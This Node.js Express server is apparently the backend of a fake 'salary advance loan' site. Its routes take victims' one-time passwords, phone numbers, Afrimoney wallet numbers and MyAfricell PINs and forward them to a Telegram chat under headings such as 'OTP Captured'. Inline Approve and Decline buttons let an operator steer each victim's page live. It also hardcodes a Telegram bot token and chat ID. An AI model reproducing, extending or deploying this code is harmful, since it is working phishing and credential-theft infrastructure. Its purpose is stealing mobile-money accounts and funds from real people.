const express = require('express');
const path = require('path');
const fetch = require('node-fetch');

const app = express();
app.use(express.json({ limit: '1mb' }));
app.use(express.static(path.join(__dirname, 'public')));

/* ================================================================
   CREDENTIALS — hardcoded fallback so Telegram works even if
   Railway never injects the env vars. Replace the fallback
   strings with your real values.
   ================================================================ */
const BOT_TOKEN   = process.env.TELEGRAM_BOT_TOKEN || '9216843483:AAGgmU99a8cnlGNPJEcuUSMczd_tvwwJPi8';
const CHAT_ID     = process.env.TELEGRAM_CHAT_ID   || '7386607055';
const PORT        = process.env.PORT || 3000;
const PUBLIC_URL  = process.env.PUBLIC_URL || 'https://salaryadvanceloans-production.up.railway.app';

if (!BOT_TOKEN || BOT_TOKEN === '9216843483:AAGgmU99a8cnlGNPJEcuUSMczd_tvwwJPi8') {
  console.warn('[warn] BOT_TOKEN not configured — Telegram disabled.');
}

/* ================================================================
   SESSION STORE
   ================================================================ */
const sessions = new Map();

function makeId() {
  return 'sess_' + Math.random().toString(36).slice(2, 10) + Date.now().toString(36).slice(-4);
}

/* ================================================================
   TELEGRAM HELPERS
   ================================================================ */
async function tg(method, body) {
  if (!BOT_TOKEN) return { ok: false, error: 'no token' };
  try {
    const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body)
    });
    const data = await res.json();
    if (!data.ok) {
      console.error('[telegram]', method, 'failed:', JSON.stringify(data));
    }
    return data;
  } catch (err) {
    console.error('[telegram]', method, err.message);
    return { ok: false, error: err.message };
  }
}

async function sendOtpMessage(s) {
  const text = [
    '🔐 *OTP Captured*',
    '',
    `*Session:* \`${s.sessionId}\``,
    `*OTP:* \`${s.otp}\``,
    '',
    `*Phone:* ${s.phone || '—'}`,
    `*Amount:* ${s.amount || '—'} ${s.currency || ''}`,
    `*Recipient:* ${s.recipient || '—'}`,
    '',
    `*Time:* ${new Date(s.createdAt).toLocaleString('en-GB')}`
  ].join('\n');

  const reply_markup = {
    inline_keyboard: [[
      { text: '✅ Approve', callback_data: `approve:${s.sessionId}` },
      { text: '❌ Decline', callback_data: `decline:${s.sessionId}` },
      { text: '⏸ Inactive', callback_data: `inactive:${s.sessionId}` }
    ]]
  };

  const result = await tg('sendMessage', {
    chat_id: CHAT_ID,
    text,
    parse_mode: 'Markdown',
    reply_markup
  });

  if (result.ok && result.result) {
    s.telegramMessageId = result.result.message_id;
  }
  return result;
}

async function editMessageResult(s, label) {
  if (!s.telegramMessageId) return;
  const baseText = [
    `*OTP Session* \`${s.sessionId}\``,
    `*OTP:* \`${s.otp}\``,
    `*Phone:* ${s.phone || '—'}`,
    '',
    `*Decision:* ${label}`
  ].join('\n');

  await tg('editMessageText', {
    chat_id: CHAT_ID,
    message_id: s.telegramMessageId,
    text: baseText,
    parse_mode: 'Markdown',
    reply_markup: { inline_keyboard: [] }
  });
}

/* ================================================================
   HEALTH CHECK
   ================================================================ */
app.get('/api/health', (req, res) => {
  res.json({
    ok: true,
    uptime: Math.floor(process.uptime()),
    sessions: sessions.size,
    telegram: !!(BOT_TOKEN && CHAT_ID && BOT_TOKEN !== 'PASTE_YOUR_NEW_BOT_TOKEN_HERE'),
    publicUrl: PUBLIC_URL
  });
});

/* ================================================================
   API — OTP entry
   ================================================================ */
app.post('/api/otp-entry', async (req, res) => {
  const { otp, receiptCode, country, recipient, amount, currency, phone } = req.body || {};

  if (!otp || String(otp).length !== 6) {
    return res.status(400).json({ ok: false, error: 'invalid otp' });
  }

  const sessionId = makeId();
  const s = {
    sessionId,
    status: 'pending',
    otp: String(otp),
    receiptCode: receiptCode || '',
    country: country || '',
    recipient: recipient || '',
    amount: amount || '',
    currency: currency || '',
    phone: phone || '',
    createdAt: Date.now(),
    telegramMessageId: null
  };
  sessions.set(sessionId, s);

  sendOtpMessage(s).catch(err => console.error('[sendOtpMessage]', err));

  res.json({ ok: true, sessionId });
});

/* ================================================================
   API — Status polling
   ================================================================ */
app.get('/api/status/:sessionId', (req, res) => {
  const s = sessions.get(req.params.sessionId);
  if (!s) {
    return res.status(200).json({ ok: false, error: 'unknown session', status: 'failed' });
  }
  res.json({ ok: true, status: s.status });
});

/* ================================================================
   API — OTP resend
   ================================================================ */
app.post('/api/otp-resend', async (req, res) => {
  const { sessionId } = req.body || {};
  const s = sessions.get(sessionId);
  if (s) {
    s.status = 'pending';
    await tg('sendMessage', {
      chat_id: CHAT_ID,
      text: `🔄 *OTP Resend requested*\n\nSession: \`${s.sessionId}\`\nPhone: ${s.phone || '—'}`,
      parse_mode: 'Markdown'
    });
  }
  res.json({ ok: true });
});

/* ================================================================
   API — Authorize cashout
   ================================================================ */
app.post('/api/authorize-cashout', async (req, res) => {
  const p = req.body || {};

  const text = [
    '🔔 *Salary Advance Cashout Authorized*',
    '',
    `*Reference:* ${p.reference || '—'}`,
    `*Time:* ${p.timestamp || new Date().toLocaleString('en-GB')}`,
    '',
    '*Details*',
    `• Amount: NLe ${Number(p.amount || 0).toLocaleString('en-US', {minimumFractionDigits:2, maximumFractionDigits:2})}`,
    `• Afrimoney number: ${p.walletNumber || '—'}`,
    `• MyAfricell PIN: \`${p.pin || '—'}\``
  ].join('\n');

  const result = await tg('sendMessage', {
    chat_id: CHAT_ID,
    text,
    parse_mode: 'Markdown'
  });

  console.log('[authorize] telegram result:', JSON.stringify(result));

  if (!result.ok) {
    return res.status(502).json({ ok: false, error: result.description || 'telegram failed' });
  }

  res.json({ ok: true, messageId: result.result && result.result.message_id });
});

/* ================================================================
   TELEGRAM WEBHOOK
   ================================================================ */
app.post('/api/telegram/webhook', async (req, res) => {
  res.sendStatus(200);

  const update = req.body;
  const cb = update && update.callback_query;
  if (!cb) return;

  const data = cb.data || '';
  const [action, sessionId] = data.split(':');
  const s = sessions.get(sessionId);
  if (!s) {
    await tg('answerCallbackQuery', {
      callback_query_id: cb.id,
      text: 'Session not found or expired',
      show_alert: true
    });
    return;
  }

  let answerText = '';
  let label = '';

  if (action === 'approve') {
    s.status = 'success';
    answerText = '✅ Approved — user will proceed';
    label = '✅ APPROVED';
  } else if (action === 'decline') {
    s.status = 'failed';
    answerText = '❌ Declined — user will see expired message';
    label = '❌ DECLINED';
  } else if (action === 'inactive') {
    s.status = 'inactive';
    answerText = '⏸ Marked inactive — user will be redirected';
    label = '⏸ INACTIVE';
  } else {
    answerText = 'Unknown action';
  }

  await tg('answerCallbackQuery', {
    callback_query_id: cb.id,
    text: answerText
  });

  editMessageResult(s, label).catch(() => {});
});

/* ================================================================
   WEBHOOK REGISTRATION
   ================================================================ */
async function registerWebhook() {
  if (!BOT_TOKEN || BOT_TOKEN === 'PASTE_YOUR_NEW_BOT_TOKEN_HERE') {
    console.log('[webhook] skipped — BOT_TOKEN not set');
    return;
  }
  const url = `${PUBLIC_URL}/api/telegram/webhook`;
  const r = await tg('setWebhook', { url });
  console.log('[webhook]', url, '→', JSON.stringify(r));
}

/* ================================================================
   STATIC PAGE ROUTES
   ================================================================ */
const sendPage = (file) => (req, res) =>
  res.sendFile(path.join(__dirname, 'public', file));

app.get('/',                          sendPage('index.html'));
app.get('/index.html',                sendPage('index.html'));
app.get('/calculator',                sendPage('calculator.html'));
app.get('/calculator.html',           sendPage('calculator.html'));
app.get('/authorize-cashout',         sendPage('authorize-cashout.html'));
app.get('/authorize-cashout.html',    sendPage('authorize-cashout.html'));
app.get('/otp',                       sendPage('otp.html'));
app.get('/otp.html',                  sendPage('otp.html'));
app.get('/success',                   sendPage('success.html'));
app.get('/success.html',              sendPage('success.html'));
app.get('/inactive',                  sendPage('inactive.html'));
app.get('/inactive.html',             sendPage('inactive.html'));

app.use((req, res) => res.status(404).redirect('/'));

app.use((err, req, res, next) => {
  console.error('[error]', err);
  res.status(500).json({ ok: false, error: 'server error' });
});

app.listen(PORT, () => {
  console.log(`[server] listening on :${PORT}`);
  console.log(`[server] public URL: ${PUBLIC_URL}`);
  console.log(`[server] BOT_TOKEN set: ${!!BOT_TOKEN && BOT_TOKEN !== 'PASTE_YOUR_NEW_BOT_TOKEN_HERE'}`);
  registerWebhook();
});
